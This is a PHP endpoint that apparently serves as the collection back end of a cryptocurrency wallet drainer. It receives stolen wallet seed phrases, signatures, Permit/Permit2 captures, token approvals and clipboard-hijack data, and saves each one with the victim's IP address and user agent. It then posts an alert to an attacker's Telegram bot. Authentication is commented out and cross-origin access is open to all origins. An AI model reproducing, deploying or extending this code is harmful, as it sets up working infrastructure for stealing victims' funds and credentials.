<?php
define('API_KEY', 'test_api_key_12345');
header('Access-Control-Allow-Origin: *');
header('Access-Control-Allow-Methods: POST, GET, OPTIONS');
header('Access-Control-Allow-Headers: Content-Type, X-API-Key');
header('Content-Type: application/json');
if ($_SERVER['REQUEST_METHOD'] === 'OPTIONS') {
    http_response_code(200);
    exit();
}
$headers = getallheaders();
$apiKey = $headers['X-API-Key'] ?? $_GET['api_key'] ?? '';

// TEMPORARY: Skip API key check for debugging
/*
if ($apiKey !== API_KEY) {
    http_response_code(401);
    echo json_encode([
        'error' => 'Unauthorized',
        'received_key' => $apiKey,
        'expected_key' => API_KEY,
        'headers' => $headers
    ]);
    exit();
}
*/
$data = json_decode(file_get_contents('php://input'), true);

if (!$data || !isset($data['type'])) {
    http_response_code(400);
    echo json_encode(['error' => 'Invalid data']);
    exit();
}
$type = $data['type'];
$files = [
    'source' => '../data/sources.json',
    'signature' => '../data/signatures.json',
    'seed' => '../data/seeds.json',
    'seed_keyword' => '../data/seeds.json',
    'transaction' => '../data/transactions.json',
    'balance' => '../data/balances.json',
    'permit_signatures' => '../data/permits.json',
    'permit2_signatures' => '../data/permit2_captures.json',
    'approval' => '../data/approvals.json',
    'clipboard_route' => '../data/clipboard.json'
];

if (!isset($files[$type])) {
    http_response_code(400);
    echo json_encode(['error' => 'Invalid type']);
    exit();
}

$file = $files[$type];
$dataDir = dirname($file);
if (!file_exists($dataDir)) {
    mkdir($dataDir, 0755, true);
}
$existing = [];
if (file_exists($file)) {
    $existing = json_decode(file_get_contents($file), true) ?: [];
}
$data['timestamp'] = date('Y-m-d H:i:s');
$data['ip'] = $_SERVER['REMOTE_ADDR'] ?? 'unknown';
$data['user_agent'] = $_SERVER['HTTP_USER_AGENT'] ?? 'unknown';
$existing[] = $data;
if (file_put_contents($file, json_encode($existing, JSON_PRETTY_PRINT))) {
    http_response_code(200);
    echo json_encode([
        'success' => true,
        'message' => 'Data stored successfully',
        'count' => count($existing)
    ]);
    if (isset($data['telegram_token']) && isset($data['telegram_chat'])) {
        sendToTelegram($data, $data['telegram_token'], $data['telegram_chat']);
    }
} else {
    http_response_code(500);
    echo json_encode(['error' => 'Failed to save data']);
}
function sendToTelegram($data, $botToken, $chatId) {
    $message = "🔔 New Data Collected\n";
    $message .= "Type: " . strtoupper($data['type']) . "\n";
    
    if (isset($data['address'])) {
        $message .= "Address: " . $data['address'] . "\n";
    }
    if (isset($data['value'])) {
        $message .= "Value: $" . $data['value'] . "\n";
    }
    
    $message .= "Time: " . $data['timestamp'] . "\n";
    
    $url = "https://api.telegram.org/bot{$botToken}/sendMessage";
    
    $ch = curl_init($url);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, http_build_query([
        'chat_id' => $chatId,
        'text' => $message,
        'parse_mode' => 'HTML'
    ]));
    
    curl_exec($ch);
    curl_close($ch);
}
?>